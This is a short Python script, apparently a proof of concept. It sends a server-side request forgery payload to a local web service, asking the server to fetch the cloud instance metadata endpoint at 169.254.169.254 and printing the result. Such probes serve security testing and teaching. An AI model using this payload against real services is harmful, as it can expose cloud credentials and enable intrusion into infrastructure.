import requests
response = requests.get("http://127.0.0.1:8000/?url=http://169.254.169.254/latest/meta-data/")
print(response.text)